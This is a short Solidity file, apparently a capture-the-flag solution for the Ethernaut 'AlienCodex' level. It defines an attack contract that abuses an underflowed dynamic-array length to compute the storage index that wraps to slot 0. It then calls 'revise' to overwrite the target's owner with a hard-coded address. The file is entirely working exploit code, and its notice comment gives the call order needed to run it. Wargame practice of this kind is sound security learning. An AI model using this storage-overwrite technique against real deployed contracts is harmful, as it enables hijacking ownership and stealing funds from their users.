// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IAlienCodex {
    function makeContact() external;

    function record(bytes32 _content) external;

    function retract() external;

    function revise(uint256 i, bytes32 _content) external;
}

/**
 * @notice before calling the changeOwnerByUnderflow, you need to call makeContact, then retract, in order to perform the changeOwnerByUnderflow
 */
contract AlienCodexAttack {
    address target;

    constructor(address _target) {
        target = _target;
    }

    function getAccessToOwnerUsingCodex() private pure returns(uint256) {
        return type(uint256).max - uint256(keccak256(abi.encode(1))) + 1;
    }

    function changeOwnerByUnderflow() public {
        uint256 i = getAccessToOwnerUsingCodex();
        IAlienCodex(target).revise(i, bytes32(uint256(uint160(0x551C7733E5ff92F5fFFb7d2f78D306176774D218))));
    }
}